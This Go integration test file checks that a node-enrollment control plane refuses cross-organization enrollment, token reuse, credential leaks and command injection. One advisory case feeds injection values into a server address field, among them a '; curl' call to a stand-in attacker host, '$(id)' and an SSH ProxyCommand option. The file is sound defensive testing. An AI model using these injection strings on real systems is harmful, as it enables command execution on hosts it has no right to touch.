//go:build linux && integration

package e2e

import (
	"bytes"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"encoding/pem"
	"errors"
	"fmt"
	"io/fs"
	"maps"
	"net/http"
	"os"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/codename-dev/codename/internal/cp/signer"
	"github.com/codename-dev/codename/internal/domain/trust"
	"github.com/codename-dev/codename/internal/gen/openapi/server"
	"github.com/codename-dev/codename/internal/platform/clock"
	"github.com/codename-dev/codename/internal/platform/work"
	"github.com/codename-dev/codename/internal/testkit"
)

// runtimeCase binds the v0.1 runtime cell of one RC advisory on the full stack: the shipped roles, the shipped agent on
// DinD nodes and requests over REST. boundary is the case's D-066 classification with its one-line reason.
type runtimeCase struct {
	id, boundary    string
	control, attack func(*testing.T, *runtimeHarness)
}

// runtimeSuite is one suite's runtime cells. prepare, when set, readies what only the suite's cells use, once, in the
// suite's subtest: what it starts ends with the suite.
type runtimeSuite struct {
	name    string
	cases   []runtimeCase
	prepare func(*runtimeHarness, *testing.T)
}

// dispatchLine records the issuance the test measured before and after a refusal: the counts of agents, agent
// certificates, signing intents, signed envelopes and receipts. The RC ledger counts the common boundary only from this
// line with equal counts.
func dispatchLine(before, after map[string]int) string {
	counts := func(issued map[string]int) string {
		var values []string
		for _, name := range slices.Sorted(maps.Keys(issued)) {
			values = append(values, strconv.Itoa(issued[name]))
		}
		return strings.Join(values, "/")
	}
	return "runtime dispatch: issued=" + counts(before) + "=" + counts(after)
}

// effectLine records the node state the test measured before and after a refusal as two digests of its printed form;
// the RC ledger counts a D effect only with equal digests.
func effectLine(before, after any, note string) string {
	return fmt.Sprintf("runtime effect D: state=%x=%x %s", sha256.Sum256(fmt.Appendf(nil, "%v", before)),
		sha256.Sum256(fmt.Appendf(nil, "%v", after)), note)
}

// commonBoundary marks D-066 (나): the control plane and the agent core enforce the advisory's boundary whatever the
// runtime adapter, so the Docker runtime is enough. Each refusal also shows that no node's engine changed and that
// nothing was issued to nodes: no agent, certificate, signing intent, signed envelope or receipt.
const commonBoundary = "(나) 공통 경계 — "

// TestRuntimeAdvisories binds the v0.1 runtime cells. The subtest path TestRuntimeAdvisories/<suite>/<advisory>/v0.1_런타임
// is the test value in cases.json. cases.json registers these cells with the integration tag alone, so the RC evidence
// runs them in a test binary of their own, apart from the control-plane cells of TestCriticalAdvisories. E2E-13 runs
// last: its preparation, the owner's backup journey, takes the most time, and the cells before it need the victim's
// enrollment while it waits.
func TestRuntimeAdvisories(t *testing.T) {
	h := newRuntimeHarness(t)
	for _, suite := range []runtimeSuite{{"E2E-02", enrollmentRuntimeCases(), nil}, {"E2E-25", tenantRuntimeCases(), nil},
		{"E2E-13", backupRuntimeCases(), (*runtimeHarness).prepareBackups}} {
		t.Run(suite.name, func(t *testing.T) {
			if suite.prepare != nil {
				suite.prepare(h, t)
			}
			h.runCases(t, "v0.1 런타임", suite.cases)
			if suite.name == "E2E-13" {
				t.Run("CT-POL-01", func(t *testing.T) {
					cases := backupPolicyContractCases()
					h.runCases(t, v01ControlPlane, cases)
					h.runCases(t, "v0.1 런타임", cases)
				})
			}
		})
	}
}

func (h *runtimeHarness) runCases(t *testing.T, cell string, cases []runtimeCase) {
	t.Helper()
	for _, advisory := range cases {
		t.Run(advisory.id+"/"+cell, func(t *testing.T) { h.run(t, advisory) })
	}
}

// runtimeHarness is one installation with an own node that enrolled and holds its session, a victim organization whose
// node enrolled and waits for approval, and a spare daemon on which attacking nodes enroll.
type runtimeHarness struct {
	s      *fullStack
	plane  *controlPlane
	tables []string
	own    *stackNode
	victim *victimTenant
	spare  testkit.DinDNode
	// attempts names the attacking nodes' directories.
	attempts int
	memo     map[string]string
	// backup is the E2E-13 cells' backup journey while their suite runs.
	backup *backupRuntime
}

func newRuntimeHarness(t *testing.T) *runtimeHarness {
	t.Helper()
	s := startFullStack(t)
	daemons := s.daemons()
	h := &runtimeHarness{s: s, plane: &controlPlane{t: t, ctx: s.ctx, admin: s.admin, installation: s.installation}, spare: daemons[2],
		memo: map[string]string{}}
	h.own = s.enrollNode(t, "own", daemons[0])
	h.victim = s.seedVictim(t, daemons[1])
	tables, err := h.plane.orgTables()
	require(t, err)
	h.tables = tables
	t.Logf("자기 조직 노드 %s(에이전트 %s) 세션 유지, 피해 조직 노드(등록 %s) 승인 대기", h.own.name, h.own.agent, h.victim.node.agent)
	return h
}

// run passes the case's control, takes a snapshot, runs the attack and requires the snapshot unchanged and no credential
// in any role log, agent output or stored row.
func (h *runtimeHarness) run(t *testing.T, advisory runtimeCase) {
	t.Log("분류 " + advisory.boundary)
	advisory.control(t, h)
	h.sessionAlive(t)
	before := h.observe(t)
	advisory.attack(t, h)
	after := h.observe(t)
	if changes := before.changes(after); len(changes) > 0 {
		t.Errorf("the refused attacks changed %v", changes)
	}
	if leaks := h.s.leakedCanaries(t); len(leaks) > 0 {
		t.Errorf("credentials leaked: %v", leaks)
	}
	h.sessionAlive(t)
	if t.Failed() {
		return
	}
	t.Log(dispatchLine(before.issued, after.issued))
	t.Log(effectLine(before, after.asserted(before), fmt.Sprintf("거부 뒤 노드 엔진 %d개 그대로, 노드 발급 %v 그대로, 피해 조직 행·설치 신원 그대로, 역할 로그·에이전트 출력·저장 행 카나리 0",
		len(after.engines), after.issued)))
	if after.storage != nil {
		t.Logf("거부 뒤 랩 저장소: %s 객체 %d개 그대로(etag 동일·추가 없음), %s 기존 객체 %d개 etag 동일", backupBucket,
			len(after.storage[backupBucket]), checkpointBucket, len(before.storage[checkpointBucket]))
	}
}

func (h *runtimeHarness) sessionAlive(t *testing.T) {
	t.Helper()
	if !h.own.session.running() || h.own.checkpoints(t) == 0 {
		t.Fatalf("the own node's session ended: %s", redacted(h.own.session.text()))
	}
}

// runtimeState is what a refused attack must leave as it was. storage, while the backup journey's lab storage runs, holds
// the entity tags of its objects by bucket and key.
type runtimeState struct {
	tenants tenantSnapshot
	issued  map[string]int
	engines map[string][]string
	victim  string
	storage map[string]map[string]string
}

// liveSessionTables are the own organization's tables the own node's live session writes to by itself: the gateway's
// receipt inbox. Their row counts are left out of the own organization's snapshot.
var liveSessionTables = []string{"receipt_inbox"}

func (h *runtimeHarness) observe(t *testing.T) runtimeState {
	t.Helper()
	tenants, err := h.plane.snapshot(h.tables, h.victim.org, h.s.org)
	require(t, err)
	for _, table := range liveSessionTables {
		delete(tenants.own, table)
	}
	engines := map[string][]string{}
	for name, daemon := range map[string]testkit.DinDNode{"own": h.own.daemon, "victim": h.victim.node.daemon, "spare": h.spare} {
		engines[name] = h.s.daemonState(t, daemon)
	}
	state := runtimeState{tenants: tenants, issued: h.s.issuance(t), engines: engines, victim: h.victim.state(t)}
	if h.backup != nil {
		state.storage = map[string]map[string]string{}
		for _, bucket := range []string{backupBucket, checkpointBucket} {
			state.storage[bucket] = h.backup.storage.objects(t, bucket)
		}
	}
	return state
}

// asserted is the part of the state a refusal must leave as it was: the checkpoint objects the worker may add while a
// cell runs are left out, as changes leaves them out.
func (r runtimeState) asserted(before runtimeState) runtimeState {
	if r.storage == nil {
		return r
	}
	storage := make(map[string]map[string]string, len(r.storage))
	for bucket, objects := range r.storage {
		kept := make(map[string]string, len(objects))
		for key, tag := range objects {
			if _, held := before.storage[bucket][key]; held || bucket != checkpointBucket {
				kept[key] = tag
			}
		}
		storage[bucket] = kept
	}
	r.storage = storage
	return r
}

func (r runtimeState) changes(after runtimeState) []string {
	changed := r.tenants.changes(after.tenants)
	for _, name := range slices.Sorted(maps.Keys(r.issued)) {
		if r.issued[name] != after.issued[name] {
			changed = append(changed, fmt.Sprintf("issued %s %d→%d", name, r.issued[name], after.issued[name]))
		}
	}
	for _, name := range slices.Sorted(maps.Keys(r.engines)) {
		if !slices.Equal(r.engines[name], after.engines[name]) {
			changed = append(changed, fmt.Sprintf("engine of the %s node: %v → %v", name, r.engines[name], after.engines[name]))
		}
	}
	if r.victim != after.victim {
		changed = append(changed, fmt.Sprintf("victim enrollment or node identity: %s → %s", r.victim, after.victim))
	}
	// The worker may add a checkpoint while a cell runs, so the checkpoint bucket may gain objects; no object may change
	// or go, and the backup bucket may not gain any.
	for _, bucket := range slices.Sorted(maps.Keys(r.storage)) {
		before, now := r.storage[bucket], after.storage[bucket]
		for _, key := range slices.Sorted(maps.Keys(before)) {
			if tag, kept := now[key]; !kept || tag != before[key] {
				changed = append(changed, fmt.Sprintf("object %s/%s changed or went", bucket, key))
			}
		}
		for _, key := range slices.Sorted(maps.Keys(now)) {
			if _, held := before[key]; !held && bucket != checkpointBucket {
				changed = append(changed, fmt.Sprintf("object %s/%s appeared", bucket, key))
			}
		}
	}
	return changed
}

// victimTenant is a second organization of the installation with a server, its target and a node that enrolled with
// the organization's token and waits for approval.
type victimTenant struct {
	s                   *fullStack
	org, server, target string
	node                *stackNode
	enrollment          *agentProcess
	fingerprint         work.Digest
}

// seedVictim prepares the victim organization. v0.1 has no REST operation that creates an organization, so, as the
// control-plane advisory harness does for its victim, the fixture writes the organization, its server and target, and
// the rows of an enrollment token as the API stores them for a token it issues. The victim's node then enrolls with the
// shipped agent at the gateway and waits for an approval that never comes.
func (s *fullStack) seedVictim(t *testing.T, daemon testkit.DinDNode) *victimTenant {
	t.Helper()
	ids, err := freshIDs("org", "server", "target", "enrollment")
	require(t, err)
	v := &victimTenant{s: s, org: ids["org"], server: ids["server"], target: ids["target"]}
	tokens, err := signer.NewEnrollmentTokens(clock.Real{}, s.tokenKey)
	require(t, err)
	credential, mac, err := tokens.MintCredential()
	require(t, err)
	var token []byte
	require(t, credential.Reveal(func(raw []byte) error { token = bytes.Clone(raw); return nil }))
	credential.Destroy()
	s.canary("enrollment token", token)
	plane := &controlPlane{t: t, ctx: s.ctx, admin: s.admin, installation: s.installation}
	require(t, plane.execute([]seedStatement{
		{"INSERT INTO codename.organizations (id,installation_id,name) VALUES ($1,$2,'rc-victim')", []any{v.org, s.installation.String()}},
		{"INSERT INTO codename.servers (org_id,id,name,roles,network_provider) VALUES ($1,$2,'rc-victim-node','{workload}','byo')",
			[]any{v.org, v.server}},
		{"INSERT INTO codename.targets (org_id,id,runtime,server_id) VALUES ($1,$2,'docker',$3)", []any{v.org, v.target, v.server}},
		{`INSERT INTO codename.enrollments (org_id,id,target_id,requested_roles,token_mac,trust_generation,expires_at,phase)
VALUES ($1,$2,$3,'{workload}',$4,1,now()+interval '9 minutes','Pending')`, []any{v.org, ids["enrollment"], v.target, mac[:]}},
		{"INSERT INTO codename.enrollment_token_index (token_mac,org_id,enrollment_id) VALUES ($1,$2,$3)",
			[]any{mac[:], v.org, ids["enrollment"]}},
	}))
	grant := enrollmentGrant{enrollment: parseID(t, ids["enrollment"]), token: token, address: "https://" + s.enrollment(),
		ca: s.nodeCAFingerprint().String()}
	v.node = s.layoutNode(t, "victim", daemon, v.org, parseID(t, v.server), parseID(t, v.target), grant)
	v.enrollment = v.node.enroll(t, token)
	v.enrollment.waitFor(t, "is waiting for approval")
	v.fingerprint = v.enrollment.fingerprint(t)
	return v
}

// state is the victim's enrollment and what its node holds: the enrollment's phase, agent and presented key, whether
// the node has a certificate and the digest of its session configuration.
func (v *victimTenant) state(t *testing.T) string {
	t.Helper()
	var phase, agent, key string
	require(t, v.s.admin.QueryRow(v.s.ctx, `SELECT phase::text, coalesce(agent_id::text,''), coalesce(encode(csr_fingerprint,'hex'),'')
FROM codename.enrollments WHERE org_id=$1 AND id=$2`, v.org, v.node.agent.String()).Scan(&phase, &agent, &key))
	_, err := os.Lstat(filepath.Join(v.node.dir, "node.pem"))
	session, readErr := os.ReadFile(filepath.Join(v.node.dir, "session.json"))
	require(t, readErr)
	return fmt.Sprintf("%s agent=%q key=%s certificate=%t session=%x", phase, agent, key, !errors.Is(err, fs.ErrNotExist),
		sha256.Sum256(session))
}

// unenrolled requires the victim's node to hold no identity: no certificate, no agent in its session configuration and
// no completed enrollment in its output.
func (v *victimTenant) unenrolled(t *testing.T) {
	t.Helper()
	unenrolledNode(t, v.node)
	if bytes.Contains(v.enrollment.text(), []byte("enrolled as agent")) {
		t.Fatalf("the victim's node enrolled: %s", redacted(v.enrollment.text()))
	}
}

func unenrolledNode(t *testing.T, node *stackNode) {
	t.Helper()
	data, err := os.ReadFile(filepath.Join(node.dir, "session.json"))
	require(t, err)
	var session map[string]any
	require(t, json.Unmarshal(data, &session))
	if _, err := os.Lstat(filepath.Join(node.dir, "node.pem")); !errors.Is(err, fs.ErrNotExist) || session["AgentID"] != nil {
		t.Fatalf("node %s holds an identity: %v", node.name, session)
	}
}

// refusedEnrollment runs the shipped enrollment command on a fresh node of the spare daemon that names org and target
// and presents token. The gateway must refuse it: the command ends with exit code 2 and the refusal, and the node holds
// no identity. It returns the fingerprint the node presented.
func (h *runtimeHarness) refusedEnrollment(t *testing.T, what, org string, target work.ID, token []byte) work.Digest {
	t.Helper()
	h.attempts++
	node := h.s.layoutNode(t, "attack-"+strconv.Itoa(h.attempts), h.spare, org, work.ID{}, target,
		enrollmentGrant{address: "https://" + h.s.enrollment(), ca: h.s.nodeCAFingerprint().String()})
	run := node.enroll(t, token)
	if code := run.exit(t); code != 2 || !bytes.Contains(run.text(), []byte("enrollment was refused")) {
		t.Fatalf("%s: exit %d: %s", what, code, redacted(run.text()))
	}
	unenrolledNode(t, node)
	t.Logf("%s: 게이트웨이 거부(종료 2, enrollment was refused), 노드 인증서·에이전트 ID 없음", what)
	return run.fingerprint(t)
}

// presented reports whether any enrollment holds fingerprint as the key a node presented.
func (h *runtimeHarness) presented(t *testing.T, fingerprint work.Digest) bool {
	t.Helper()
	var stored bool
	require(t, h.s.admin.QueryRow(h.s.ctx, "SELECT EXISTS (SELECT FROM codename.enrollments WHERE csr_fingerprint=$1)",
		fingerprint[:]).Scan(&stored))
	return stored
}

// ownPath is a path under the own organization and victimPath one under the victim's.
func (h *runtimeHarness) ownPath(path string) string {
	return "/api/v1/organizations/" + h.s.org + path
}

func (h *runtimeHarness) victimPath(path string) string {
	return "/api/v1/organizations/" + h.victim.org + path
}

func (h *runtimeHarness) get(t *testing.T, path string) apiReply {
	t.Helper()
	return h.s.api.call(t, http.MethodGet, path, h.s.owner.session, nil, nil)
}

func (h *runtimeHarness) post(t *testing.T, path string, body any, headers map[string]string) apiReply {
	t.Helper()
	return h.s.api.call(t, http.MethodPost, path, h.s.owner.session, body, headers)
}

// listedUIDs lists the UIDs of a collection's first page.
func (h *runtimeHarness) listedUIDs(t *testing.T, path string) []string {
	t.Helper()
	var uids []string
	for _, item := range h.s.listed(t, path) {
		uids = append(uids, item.Metadata.UID)
	}
	return uids
}

// enrollmentUIDs lists the UIDs of an organization's enrollments on the first page. An enrollment status carries its
// UID at the top level, not in metadata.
func (h *runtimeHarness) enrollmentUIDs(t *testing.T, org string) []string {
	t.Helper()
	var page struct {
		Items []struct {
			UID string `json:"uid"`
		} `json:"items"`
	}
	path := "/api/v1/organizations/" + org + "/enrollments"
	decode(t, h.get(t, path), http.StatusOK, "list "+path, &page)
	uids := make([]string, 0, len(page.Items))
	for _, item := range page.Items {
		uids = append(uids, item.UID)
	}
	return uids
}

// nodeSecrets are the own node's private keys in the forms a row, response or log line could carry them.
func (h *runtimeHarness) nodeSecrets(t *testing.T) [][]byte {
	t.Helper()
	block, err := os.ReadFile(filepath.Join(h.own.dir, "node.key"))
	require(t, err)
	decoded, _ := pem.Decode(block)
	if decoded == nil {
		t.Fatal("the own node's identity key is not PEM")
	}
	secrets := [][]byte{[]byte(base64.StdEncoding.EncodeToString(decoded.Bytes)), []byte(hex.EncodeToString(decoded.Bytes))}
	if state, err := os.ReadFile(filepath.Join(h.own.dir, "state", "enrollment.json")); err == nil {
		var staged struct{ SealingKey []byte }
		require(t, json.Unmarshal(state, &staged))
		if len(staged.SealingKey) > 0 {
			secrets = append(secrets, []byte(base64.StdEncoding.EncodeToString(staged.SealingKey)), []byte(hex.EncodeToString(staged.SealingKey)))
		}
	}
	return secrets
}

// approvalBody is an approval of the victim's enrollment with the key its node presented.
func (h *runtimeHarness) approvalBody() server.EnrollmentApprovalInput {
	return server.EnrollmentApprovalInput{Fingerprint: "sha256:" + h.victim.fingerprint.String(), BaseGeneration: 1}
}

// tenantRuntimeCases are the E2E-25 runtime bindings of the advisories E2E-25 shares with E2E-02. At a node, the
// journey's organization and target boundary is the enrollment's binding to them, so these run the E2E-02 cases again
// within E2E-25, as the control-plane harness uses the same attacks for both suites.
func tenantRuntimeCases() []runtimeCase {
	var cases []runtimeCase
	for _, advisory := range enrollmentRuntimeCases() {
		if slices.Contains([]string{"GHSA-v2pj-9x4j-7hcj", "GHSA-3w2c-jfr2-9pg9", "GHSA-wg8x-cgq4-vjxj"}, advisory.id) {
			cases = append(cases, advisory)
		}
	}
	return cases
}

// enrollmentRuntimeCases are the E2E-02 runtime bindings: a node enrolls with a one-time token scoped to its
// organization and target, the owner approves the key the node presented, and the node then holds an mTLS session.
func enrollmentRuntimeCases() []runtimeCase {
	return []runtimeCase{
		{"GHSA-v2pj-9x4j-7hcj", commonBoundary + "토큰의 조직·대상 결속과 서버 편집의 키 거부는 API·게이트웨이·서명기와 에이전트 등록 코어가 집행하고 런타임 어댑터를 거치지 않는다.",
			func(t *testing.T, h *runtimeHarness) {
				allowed(t, h.get(t, h.ownPath("/servers/"+h.own.server.String())), http.StatusOK)
				allowed(t, h.post(t, h.ownPath("/servers/"+h.own.server.String()+"/edit/plan"), serverPlan(h.own.name), idempotent()), http.StatusCreated)
				registered, _ := h.s.addServer(t, fresh("rc-spare"), "workload")
				grant := h.s.grantEnrollment(t, registered, "workload")
				h.memo["spare-token"], h.memo["spare-enrollment"] = string(grant.token), grant.enrollment.String()
			},
			func(t *testing.T, h *runtimeHarness) {
				token := []byte(h.memo["spare-token"])
				foreign := h.refusedEnrollment(t, "다른 조직의 대상을 주장한 노드", h.victim.org, parseID(t, h.victim.target), token)
				crossed := h.refusedEnrollment(t, "같은 조직의 다른 서버 대상을 주장한 노드", h.s.org, h.own.target, token)
				if h.presented(t, foreign) || h.presented(t, crossed) {
					t.Fatal("an enrollment holds the key of a refused node, which the owner could then approve")
				}
				edit := h.ownPath("/servers/" + h.own.server.String() + "/edit/plan")
				invalid(t, h.post(t, edit, with(serverPlan(h.own.name), map[string]any{"sshKeyRef": h.victim.server}), idempotent()))
				invalid(t, h.post(t, edit, withSpec(serverPlan(h.own.name), map[string]any{"privateKey": "-----BEGIN OPENSSH PRIVATE KEY-----"}),
					idempotent()))
				hidden(t, h.post(t, h.victimPath("/servers/"+h.victim.server+"/edit/plan"), serverPlan(h.own.name), idempotent()))
			}},
		{"GHSA-w9cp-jqfw-4xj9", commonBoundary + "등록 토큰과 노드 키가 응답·역할 로그·저장 행에 남지 않고 다른 조직의 에이전트가 보이지 않는 것은 API·서명기·게이트웨이와 에이전트 코어의 경계다.",
			func(t *testing.T, h *runtimeHarness) {
				if agents := h.listedUIDs(t, h.ownPath("/agents")); !slices.Contains(agents, h.own.agent.String()) {
					t.Fatalf("the own agent is not listed: %v", agents)
				}
				allowed(t, h.get(t, h.ownPath("/agents/"+h.own.agent.String())), http.StatusOK)
				for _, secret := range h.nodeSecrets(t) {
					h.s.canary("node key", secret)
				}
			},
			func(t *testing.T, h *runtimeHarness) {
				agents := h.listedUIDs(t, h.ownPath("/agents"))
				enrollments := h.enrollmentUIDs(t, h.s.org)
				if slices.Contains(enrollments, h.victim.node.agent.String()) || !slices.Contains(enrollments, h.own.agent.String()) ||
					len(agents) != 1 {
					t.Fatalf("own lists show agents %q and enrollments %q", agents, enrollments)
				}
				hidden(t, h.get(t, h.victimPath("/agents")))
				hidden(t, h.get(t, h.victimPath("/enrollments/"+h.victim.node.agent.String())))
				hidden(t, h.get(t, h.ownPath("/enrollments/"+h.victim.node.agent.String())))
				// Every reply, these answers as much as the refusals above, passes the stack's credential scan.
				for _, path := range []string{"/enrollments", "/enrollments/" + h.own.agent.String(), "/tokens", "/agents/" + h.own.agent.String()} {
					allowed(t, h.get(t, h.ownPath(path)), http.StatusOK)
				}
			}},
		{"GHSA-3w2c-jfr2-9pg9", commonBoundary + "등록 승인의 조직·대상 결속은 API·서명기의 경계이며 승인 거부 뒤 노드 인증서 발급 0은 런타임 어댑터와 무관하다.",
			func(t *testing.T, h *runtimeHarness) {
				var state enrollmentState
				decode(t, h.get(t, h.own.enrollmentPath()), http.StatusOK, "own enrollment", &state)
				if state.Phase != "Approved" {
					t.Fatalf("own enrollment is %s", state.Phase)
				}
				// The proof carries exactly the intent of the victim's approval, so only the organization and target binding
				// can refuse it.
				h.memo["victim-approval"] = h.s.stepUp(t, "approveEnrollment", h.victim.node.agent,
					trust.EnrollmentApprovalDigest(h.victim.node.agent, parseID(t, h.victim.org), h.victim.fingerprint, work.ID{}))
			},
			func(t *testing.T, h *runtimeHarness) {
				approve := "/enrollments/" + h.victim.node.agent.String() + "/approve"
				hidden(t, h.post(t, h.victimPath(approve), h.approvalBody(), idempotentWith(h.memo["victim-approval"])))
				hidden(t, h.post(t, h.ownPath(approve), h.approvalBody(), idempotentWith(h.memo["victim-approval"])))
				hidden(t, h.post(t, h.victimPath(approve), h.approvalBody(), idempotentWith(forgedProof())))
				invalid(t, h.post(t, h.ownPath("/servers/plan"),
					withSpec(newServerPlan(fresh("rc-server")), map[string]any{"privateKey": "-----BEGIN OPENSSH PRIVATE KEY-----"}), idempotent()))
				h.victim.unenrolled(t)
			}},
		{"GHSA-9wqm-fg79-4748", commonBoundary + "CP는 노드에 SSH로 접속하지 않고 주소·역할 입력을 명령으로 실행하지 않는다는 고정 실행 경계는 CP 역할과 에이전트 코어의 경계다.",
			func(t *testing.T, h *runtimeHarness) {
				allowed(t, h.post(t, h.ownPath("/servers/plan"), newServerPlan(fresh("rc-server")), idempotent()), http.StatusCreated)
			},
			func(t *testing.T, h *runtimeHarness) {
				for _, address := range []string{"10.0.0.1; curl https://attacker.example.test", "$(id)", "-oProxyCommand=id"} {
					invalid(t, h.post(t, h.ownPath("/servers/plan"),
						withSpec(newServerPlan(fresh("rc-server")), map[string]any{"network": map[string]any{"provider": "byo", "privateAddress": address}}),
						idempotent()))
				}
				invalid(t, h.post(t, h.ownPath("/servers/plan"), withSpec(newServerPlan(fresh("rc-server")), map[string]any{"roles": []string{"ssh"}}),
					idempotent()))
				hidden(t, h.get(t, h.ownPath("/ssh-keys")))
				hidden(t, h.post(t, h.ownPath("/servers/"+h.own.server.String()+"/install"), map[string]any{}, idempotent()))
			}},
		{"GHSA-wg8x-cgq4-vjxj", commonBoundary + "등록 토큰의 1회 소비와 조직·대상 결속, 다른 조직 등록의 비노출은 게이트웨이·서명기·API의 경계다.",
			func(t *testing.T, h *runtimeHarness) {
				if enrollments := h.enrollmentUIDs(t, h.s.org); !slices.Contains(enrollments, h.own.agent.String()) {
					t.Fatalf("the own enrollment is not listed: %q", enrollments)
				}
			},
			func(t *testing.T, h *runtimeHarness) {
				h.refusedEnrollment(t, "소비된 자기 조직 토큰을 다시 쓴 노드", h.s.org, h.own.target, h.own.token)
				h.refusedEnrollment(t, "소비된 피해 조직 토큰을 다시 쓴 노드", h.victim.org, parseID(t, h.victim.target), h.victim.node.token)
				hidden(t, h.get(t, h.victimPath("/enrollments")))
				hidden(t, h.get(t, h.victimPath("/enrollments/"+h.victim.node.agent.String())))
				hidden(t, h.get(t, h.ownPath("/enrollments/"+h.victim.node.agent.String())))
				h.victim.unenrolled(t)
			}},
	}
}

// scanReply requires that a reply carries none of the credentials the role logs and stored rows may not carry, the
// canaries and the owner's, in its body or headers, but those it may: permitted are the credentials the reply issues
// to its caller. The stack's management client passes every reply here, refusals as much as answers, before the
// caller reads it; a credential a reply issues is listed only once the caller read it. A failure names the credential
// by its label and the part of the reply that carried it.
func (s *fullStack) scanReply(t *testing.T, reply apiReply, permitted ...[]byte) {
	t.Helper()
	parts := map[string][]byte{"body": reply.body}
	for name, values := range reply.header {
		parts["header "+name] = []byte(strings.Join(values, "\n"))
	}
	for _, secret := range s.credentials() {
		if len(secret) == 0 || slices.ContainsFunc(permitted, func(issued []byte) bool { return bytes.Equal(issued, secret) }) {
			continue
		}
		for _, part := range slices.Sorted(maps.Keys(parts)) {
			if bytes.Contains(parts[part], secret) {
				t.Fatalf("%s %s carries %s in its %s", reply.method, redacted(reply.path), runSecrets.label(secret), part)
			}
		}
	}
}
